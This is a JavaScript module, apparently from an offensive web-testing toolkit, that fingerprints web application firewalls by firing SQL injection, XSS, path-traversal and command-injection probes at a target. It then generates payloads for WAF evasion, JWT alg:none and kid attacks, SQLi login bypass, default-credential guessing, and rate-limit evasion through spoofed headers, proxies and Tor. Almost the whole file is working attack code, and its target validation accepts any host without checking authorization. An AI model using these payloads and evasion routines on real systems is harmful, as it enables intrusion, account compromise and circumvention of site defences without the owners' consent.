#!/usr/bin/env node
/**
 * Bypass Engine v1 — WAF contournement, auth bypass, rate-limit bypass, payload encoding
 *
 * Capabilities :
 * - WAF fingerprinting (Cloudflare, AWS WAF, Akamai, F5, ModSecurity, Imperva, etc.)
 * - WAF bypass : encodings chains, case mutation, comment injection, param pollution
 * - Auth bypass : JWT manipulation, OAuth misconfiguration, basic auth brute, session replay
 * - Rate-limit bypass : IP rotation, header spoofing, distributed timing
 * - Payload encoding : 15+ encodings (base64, hex, unicode, UTF-16, double URL, etc.)
 * - IP rotation : proxy fallback, Tor, header-based spoofing (X-Forwarded-For)
 * - Anti-automation : browser emulation, timing jitter, header mutation
 */
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class BypassEngine {
  constructor(config = {}) {
    this.cfg = {
      outputDir: config.outputDir || path.join(__dirname, '..', 'output', 'bypass'),
      proxiesFile: config.proxiesFile || config.proxyFile || path.join(__dirname, '..', 'proxies.txt'),
      torEnabled: config.torEnabled || false,
      maxEncodingChains: config.maxEncodingChains || 20,
      userAgentsFile: config.userAgentsFile || path.join(__dirname, '..', 'wordlists', 'user-agents.txt'),
      ...config
    };
    if (!fs.existsSync(this.cfg.outputDir)) fs.mkdirSync(this.cfg.outputDir, { recursive: true });
    this.findings = [];
    this.proxies = [];
    this._loadProxies();
  }

  _loadProxies() {
    try {
      if (fs.existsSync(this.cfg.proxiesFile)) {
        this.proxies = fs.readFileSync(this.cfg.proxiesFile, 'utf8').split('\n').map(l => l.trim()).filter(Boolean);
      }
    } catch {}
  }

  async run(target, context = {}) {
    this.log = context.log || ((m) => console.log('[BYPASS]', m));
    this.log(`Starting bypass analysis for ${target}`);

    const wafType = context.wafType || '';
    const findings = context.findings || [];
    const techStack = context.techStack || [];

    // Phase 1: WAF fingerprinting
    const wafProfile = await this._fingerprintWAF(target);

    // Phase 2: Generate WAF bypass strategies
    const wafBypasses = this._generateWafBypasses(wafProfile);

    // Phase 3: Auth bypass assessment
    const authBypasses = await this._assessAuthBypass(target, techStack);

    // Phase 4: Rate-limit bypass strategies
    const rateLimitBypasses = this._generateRateLimitBypasses(target);

    // Phase 5: Payload encoding chains
    const encodingChains = this._generateEncodingChains(this.cfg.maxEncodingChains);

    // Phase 6: Generate anti-automation profile
    const antiAutomation = this._generateAntiAutomationProfile();

    const reportPath = path.join(this.cfg.outputDir, `bypass_report_${Date.now()}.json`);
    const report = {
      target, wafProfile, wafBypasses, authBypasses,
      rateLimitBypasses, encodingChains, antiAutomation,
      findings: this.findings
    };
    fs.writeFileSync(reportPath, JSON.stringify(report, null, 2));

    return {
      findings: this.findings,
      wafProfile,
      wafBypasses,
      authBypasses,
      encodingChains,
      antiAutomation,
      reportPath
    };
  }

  /**
   * Phase 1: WAF Fingerprinting avancé
   */
  async _fingerprintWAF(target) {
    this.log('[BYPASS] WAF fingerprinting');

    const profile = { detected: false, type: 'unknown', version: null, rules: [], bypasses: [] };
    const axios = require('axios');
    const headers = { 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' };

    try {
      // Test with malicious payloads to trigger WAF
      const testPayloads = [
        { name: 'SQLi', payload: "' OR 1=1--", header: "' OR 1=1--" },
        { name: 'XSS', payload: "<script>alert(1)</script>", header: "<script>alert(1)</script>" },
        { name: 'PathTraversal', payload: "../../../etc/passwd", header: "../../../etc/passwd" },
        { name: 'Command', payload: "; whoami", header: "; whoami" },
      ];

      for (const test of testPayloads) {
        try {
          const resp = await axios.get(`${target}?q=${encodeURIComponent(test.payload)}`, {
            timeout: 10000, validateStatus: () => true, headers
          });

          // WAF detection via response analysis
          const status = resp.status;
          const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);
          const respHeaders = resp.headers || {};

          // Status-based detection
          if (status === 403 || status === 406 || status === 429) {
            profile.detected = true;

            // Identify WAF by response headers
            const server = (respHeaders['server'] || '').toLowerCase();
            const cfRay = respHeaders['cf-ray'];
            const xSlas = respHeaders['x-slas'] || respHeaders['x-slas-*'];

            if (cfRay || respHeaders['cf-cache-status']) {
              profile.type = 'Cloudflare';
              profile.bypasses.push('Cloudflare: use XMLRPC bypass, cache deception, origin IP discovery');
            } else if (server.includes('awselb') || respHeaders['x-amz-cf-pop'] || respHeaders['x-amzn-requestid']) {
              profile.type = 'AWS WAF';
              profile.bypasses.push('AWS WAF: use case mutation, parameter pollution, large payloads');
            } else if (respHeaders['x-akamai-staging'] || respHeaders['x-akamai-request-id']) {
              profile.type = 'Akamai';
              profile.bypasses.push('Akamai: use chunked transfer encoding, HTTP/1.0 downgrade');
            } else if (server.includes('bigip') || respHeaders['x-connection-hash']) {
              profile.type = 'F5 BIG-IP ASM';
              profile.bypasses.push('F5: use HTTP smuggling, parameter name fuzzing');
            } else if (body.includes('ModSecurity') || respHeaders['x-modsecurity'] || respHeaders['x-modsecurity-id']) {
              profile.type = 'ModSecurity';
              profile.bypasses.push('ModSecurity: use comment injection, line breaks, mixed encoding');
            } else if (body.includes('imperva') || respHeaders['x-cdn'] === 'Imperva') {
              profile.type = 'Imperva';
              profile.bypasses.push('Imperva: use chunked encoding, null bytes, Unicode encoding');
            } else if (status === 406) {
              profile.type = 'Generic WAF (406)';
              profile.bypasses.push('Try Content-Type manipulation, Accept header fuzzing');
            } else {
              profile.type = 'Generic WAF';
              profile.bypasses.push('Use encoding chains, timing variation, distributed sources');
            }

            profile.evidence = `Triggered by: ${test.name}\nHTTP ${status}\nServer: ${respHeaders['server'] || 'unknown'}`;
            break;
          }

          // WAF detection via body content
          const bodyLower = body.toLowerCase();
          if (bodyLower.includes('blocked') || bodyLower.includes('denied') || bodyLower.includes('rejected') ||
              bodyLower.includes('security') || bodyLower.includes('waf') || bodyLower.includes('malicious') ||
              bodyLower.includes('suspicious') || bodyLower.includes('automated')) {
            profile.detected = true;
            profile.type = 'WAF (text signature)';
            profile.evidence = `Body match: ${body.slice(0, 300)}`;
            break;
          }
        } catch {}
      }

      if (profile.detected) {
        this.findings.push({
          type: 'waf_detected', severity: 'medium',
          detail: `WAF detected: ${profile.type}`,
          evidence: profile.evidence || '',
          tool: 'bypass-engine'
        });
        this.log(`[BYPASS] WAF: ${profile.type}`);
      } else {
        this.log('[BYPASS] No WAF detected');
      }

    } catch (e) {
      this.log(`[BYPASS] Fingerprint error: ${e.message}`, 'warn');
    }

    return profile;
  }

  /**
   * Phase 2: WAF bypass strategies
   */
  _generateWafBypasses(wafProfile) {
    const bypasses = [];

    if (!wafProfile.detected) {
      bypasses.push({
        name: 'No WAF — Standard exploitation',
        technique: 'Direct payload injection without encoding',
        payloads: ["' OR '1'='1", '<script>alert(1)</script>']
      });
      return bypasses;
    }

    const waf = wafProfile.type.toLowerCase();

    // Common bypass techniques that work across WAFs
    bypasses.push({
      name: 'Case mutation',
      technique: 'Alternate upper/lower case in payload keywords',
      payloads: ["' oR '1'='1", '<sCrIpT>alert(1)</sCrIpT>', 'UnIoN SeLeCt'],
      effectiveness: waf.includes('cloudflare') || waf.includes('modsecurity') ? 80 : 50
    });

    bypasses.push({
      name: 'Comment injection',
      technique: 'Insert inline comments in SQL keywords',
      payloads: ["' /**/OR/**/1=1--", "UN/**/ION/**/SEL/**/ECT"],
      effectiveness: waf.includes('modsecurity') ? 85 : 60
    });

    bypasses.push({
      name: 'Double URL encoding',
      technique: 'URL-encode payload twice',
      payloads: ["%2527%2520OR%25201%253D1--", "%253Cscript%253Ealert(1)%253C/script%253E"],
      effectiveness: 70
    });

    bypasses.push({
      name: 'Parameter pollution',
      technique: 'Send duplicate parameters to confuse WAF parsers',
      payloads: ["id=1&id=1' OR '1'='1", "id=1&id=1 UNION SELECT--"],
      effectiveness: 65
    });

    bypasses.push({
      name: 'Unicode encoding',
      technique: 'Encode payload characters as Unicode codepoints',
      payloads: ["%u0027%u0020OR%u00201%u003D1", "\\u0027\\u0020OR\\u00201\\u003D1"],
      effectiveness: 60
    });

    bypasses.push({
      name: 'Null byte injection',
      technique: 'Insert null bytes to terminate WAF parsing but pass to backend',
      payloads: ["1'%00OR%001%00=%001--", "%00<script>alert(1)</script>"],
      effectiveness: 55
    });

    bypasses.push({
      name: 'HTTP Parameter Pollution (HPP)',
      technique: 'Exploit differing parameter parsing between WAF and backend',
      payloads: ["id=1&id=2&id=1' UNION SELECT--", "?id=1&id=1' ORDER BY 100--"],
      effectiveness: 75
    });

    // WAF-specific bypasses
    if (waf.includes('cloudflare')) {
      bypasses.push({
        name: 'Cloudflare — Origin IP bypass',
        technique: 'Find real server IP via Shodan, Censys, historical DNS, or SSL cert transparency',
        payloads: ['Use shodan.io to find origin IP, bypass Cloudflare entirely'],
        effectiveness: 90
      });
      bypasses.push({
        name: 'Cloudflare — cache-based bypass',
        technique: 'Use cache deception or non-standard paths to reach origin directly',
        payloads: ['/../admin', '/%2e%2e/admin', '/admin%00'],
        effectiveness: 70
      });
    }

    if (waf.includes('aws')) {
      bypasses.push({
        name: 'AWS WAF — large payload bypass',
        technique: 'AWS WAF has a max body inspection size — send payloads larger than limit',
        payloads: ['A'.repeat(9000) + "' OR '1'='1", 'A'.repeat(9000) + '<script>alert(1)</script>'],
        effectiveness: 80
      });
    }

    bypasses.push({
      name: 'Content-Type manipulation',
      technique: 'Change Content-Type to bypass WAF content inspection',
      payloads: ['application/x-www-form-urlencoded', 'multipart/form-data', 'application/json', 'text/xml', 'application/octet-stream'],
      effectiveness: 60
    });

    bypasses.push({
      name: 'Encoding sandwich',
      technique: 'Combine multiple encodings (base64 + URL + unicode)',
      payloads: ['BASE64(URL(UNICODE(payload)))'],
      effectiveness: 75
    });

    for (const bp of bypasses) {
      this.findings.push({
        type: 'waf_bypass_strategy', severity: 'info',
        detail: `WAF bypass: ${bp.name} (effectiveness: ${bp.effectiveness || '?/'}100)`,
        evidence: bp.technique, tool: 'bypass-engine'
      });
    }

    return bypasses;
  }

  /**
   * Phase 3: Auth bypass assessment
   */
  async _assessAuthBypass(target, techStack) {
    this.log('[BYPASS] Auth bypass assessment');
    const bypasses = [];

    const tech = techStack.join(' ').toLowerCase();

    // JWT attacks
    if (tech.includes('jwt') || tech.includes('api') || tech.includes('oauth')) {
      bypasses.push({
        name: 'JWT alg:none attack',
        technique: 'Change JWT algorithm to "none" and remove signature',
        payload: '{"alg":"none"}',
        steps: ['Decode JWT', 'Change alg to "none"', 'Remove signature part', 'Send modified token']
      });

      bypasses.push({
        name: 'JWT weak secret cracking',
        technique: 'Brute-force JWT HMAC secret with common passwords',
        payload: 'hashcat -m 16500 jwt.txt wordlist.txt',
        tools: ['hashcat -m 16500', 'jwt_tool', 'jwt-cracker']
      });

      bypasses.push({
        name: 'JWT kid injection',
        technique: 'Inject path traversal or SQLi in kid header',
        payload: '{"kid":"../../../../etc/passwd"}',
        mitigation: 'Validate kid header against whitelist'
      });

      bypasses.push({
        name: 'OAuth misconfiguration',
        technique: 'CSRF no state param, redirect_uri bypass, token leak via referer',
        payload: 'Check OAuth flow for state parameter, redirect_uri open redirect',
      });
    }

    // Session attacks
    bypasses.push({
      name: 'Session fixation',
      technique: 'Set session ID before login, then use post-login to hijack',
      payload: 'Set-Cookie: sessionid=known_value_123; path=/'
    });

    bypasses.push({
      name: 'Insecure cookie flags',
      technique: 'Check missing HttpOnly, Secure, SameSite flags',
      payload: 'Document.cookie analysis via browser agent'
    });

    // Basic auth / form auth
    bypasses.push({
      name: 'SQLi login bypass',
      technique: 'Bypass authentication forms via SQL injection',
      payloads: ["' OR '1'='1' --", "admin'--", "admin' OR '1'='1", "admin') OR ('1'='1"],
      endpoints: ['/login', '/admin', '/auth', '/api/login']
    });

    bypasses.push({
      name: 'Default credentials',
      technique: 'Test common default credentials',
      payloads: ['admin:admin', 'admin:password', 'root:root', 'admin:123456', 'administrator:administrator'],
      endpoints: ['/admin', '/login', '/panel', '/dashboard', '/console']
    });

    bypasses.push({
      name: 'Path traversal auth bypass',
      technique: 'Access admin pages by traversing to them directly',
      payloads: ['/admin', '/../admin', '/%2e%2e/admin', '/;/admin', '/.//admin']
    });

    for (const bp of bypasses) {
      this.findings.push({
        type: 'auth_bypass_strategy', severity: 'info',
        detail: `Auth bypass: ${bp.name}`,
        evidence: bp.technique, tool: 'bypass-engine'
      });
    }

    return bypasses;
  }

  /**
   * Phase 4: Rate-limit bypass strategies
   */
  _generateRateLimitBypasses(target) {
    const bypasses = [];

    bypasses.push({
      name: 'X-Forwarded-For rotation',
      technique: 'Rotate X-Forwarded-For IP to bypass rate limits',
      code: `// Rotate IP in each request\nconst ips = Array.from({length:100}, (_,i) => \`10.0.0.\${i}\`);\nlet idx = 0;\n// Set header: X-Forwarded-For: \${ips[idx++ % ips.length]}`
    });

    bypasses.push({
      name: 'Distributed timing attack',
      technique: 'Spread requests across time window to stay under rate limit',
      code: '// Calculate remaining capacity\nconst limit = 100; // requests per minute\nconst interval = 60000 / limit; // 600ms between requests\n// Add ±20% jitter'
    });

    bypasses.push({
      name: 'Multiple header spoofing',
      technique: 'Spoof different headers to appear as different clients',
      headers: ['X-Forwarded-For', 'X-Real-IP', 'X-Client-IP', 'CF-Connecting-IP', 'True-Client-IP', 'X-Originating-IP', 'X-Remote-IP', 'X-Remote-Addr', 'X-Forwarded-Host', 'X-Orig-IP']
    });

    bypasses.push({
      name: 'Proxy rotation',
      technique: 'Rotate through proxies to distribute requests',
      code: `// Available proxies\n${this.proxies.slice(0, 5).join('\n')}${this.proxies.length > 5 ? `\n... ${this.proxies.length - 5} more proxies` : '\nNo proxies configured — add to proxies.txt'}`
    });

    bypasses.push({
      name: 'Method fuzzing',
      technique: 'Change HTTP method to bypass rate-limit rules',
      methods: ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD', 'CONNECT', 'TRACE', 'INVENTED']
    });

    if (this.cfg.torEnabled) {
      bypasses.push({
        name: 'Tor circuit switching',
        technique: 'Switch Tor circuit after each request for per-request IP change',
        code: 'exec: echo -e "AUTHENTICATE\\r\\nSIGNAL NEWNYM\\r\\n" | nc 127.0.0.1 9051'
      });
    }

    for (const bp of bypasses) {
      this.findings.push({
        type: 'rate_limit_bypass', severity: 'info',
        detail: `Rate-limit bypass: ${bp.name}`,
        evidence: bp.code || bp.headers?.join(', ') || bp.methods?.join(', ') || bp.technique,
        tool: 'bypass-engine'
      });
    }

    return bypasses;
  }

  /**
   * Phase 5: Payload encoding chains
   */
  _generateEncodingChains(maxChains) {
    const chains = [];

    const encodings = [
      { name: 'none', encode: (p) => p },
      { name: 'URL encode', encode: (p) => encodeURIComponent(p) },
      { name: 'double URL', encode: (p) => encodeURIComponent(encodeURIComponent(p)) },
      { name: 'hex encode', encode: (p) => Buffer.from(p).toString('hex') },
      { name: 'base64', encode: (p) => Buffer.from(p).toString('base64') },
      { name: 'Unicode escape', encode: (p) => p.split('').map(c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join('') },
      { name: 'HTML entities', encode: (p) => p.split('').map(c => '&#' + c.charCodeAt(0) + ';').join('') },
      { name: 'octal', encode: (p) => p.split('').map(c => '\\' + c.charCodeAt(0).toString(8)).join('') },
      { name: 'UTF-16 BE', encode: (p) => Buffer.from(p, 'utf16le').toString() || p },
      { name: 'lower hex', encode: (p) => p.split('').map(c => '%' + c.charCodeAt(0).toString(16).padStart(2, '0').toUpperCase()).join('') },
    ];

    const samples = ["' OR 1=1--", '<script>alert(1)</script>', '../../../etc/passwd', '; whoami', 'UNION SELECT * FROM users'];

    // Generate encoding chains (combinations of encodings)
    let count = 0;
    for (let depth = 1; depth <= 3 && count < maxChains; depth++) {
      const generateCombinations = (prefix, remaining) => {
        if (count >= maxChains) return;
        if (remaining === 0) {
          const name = prefix.map(e => e.name).join(' → ');
          chains.push({
            name: `Encoding chain: ${name}`,
            depth,
            encodings: prefix.map(e => e.name),
            sample: samples.slice(0, 2).map(s => {
              let encoded = s;
              for (const e of prefix) encoded = e.encode(encoded);
              return encoded.slice(0, 100);
            }),
            effectiveness: depth === 1 ? 50 : depth === 2 ? 65 : 75
          });
          count++;
          return;
        }
        for (const enc of encodings) {
          if (enc.name === 'none') continue;
          generateCombinations([...prefix, enc], remaining - 1);
        }
      };
      generateCombinations([], depth);
    }

    return chains;
  }

  /**
   * Phase 6: Anti-automation profile
   */
  _generateAntiAutomationProfile() {
    // Generate realistic browser fingerprint
    const userAgents = [
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
      'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
      'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0',
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
      'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    ];

    const acceptLanguages = ['en-US,en;q=0.9', 'en-GB,en;q=0.8', 'fr-FR,fr;q=0.9,en;q=0.6', 'de-DE,de;q=0.9,en;q=0.5'];

    return {
      userAgents,
      acceptLanguages,
      timingJitter: { min: 200, max: 3000 },
      headerOrder: ['Host', 'User-Agent', 'Accept', 'Accept-Language', 'Accept-Encoding', 'Connection', 'Referer', 'Cookie'],
      recommendedProfile: {
        userAgent: userAgents[2], // Linux Firefox — most common for devs
        language: acceptLanguages[0],
        jitter: '500-1500ms between requests',
        rotateInterval: 'Every 5 requests, rotate UA and delay pattern'
      }
    };
  }

  /**
   * Encode a payload through a chain
   */
  encodePayload(payload, encodingChain) {
    // encodingChain is an array of encoding names
    let encoded = payload;
    // Simple implementations
    for (const enc of encodingChain) {
      switch (enc) {
        case 'URL encode': encoded = encodeURIComponent(encoded); break;
        case 'double URL': encoded = encodeURIComponent(encodeURIComponent(encoded)); break;
        case 'hex encode': encoded = Buffer.from(encoded).toString('hex'); break;
        case 'base64': encoded = Buffer.from(encoded).toString('base64'); break;
        case 'lower hex': encoded = encoded.split('').map(c => '%' + c.charCodeAt(0).toString(16).padStart(2, '0')).join(''); break;
        case 'Unicode escape': encoded = encoded.split('').map(c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join(''); break;
        case 'HTML entities': encoded = encoded.split('').map(c => '&#' + c.charCodeAt(0) + ';').join(''); break;
        case 'octal': encoded = encoded.split('').map(c => '\\' + c.charCodeAt(0).toString(8)).join(''); break;
        // none or unknown = passthrough
      }
    }
    return encoded;
  }

  validateTarget(target) { return true; }

  getStatus() {
    return {
      loaded: true,
      capabilities: ['waf_fingerprinting', 'waf_bypass', 'auth_bypass', 'rate_limit_bypass', 'payload_encoding', 'anti_automation', 'proxy_rotation'],
      tools: ['axios', 'proxy_rotation'],
      proxiesLoaded: this.proxies.length
    };
  }
}

module.exports = BypassEngine;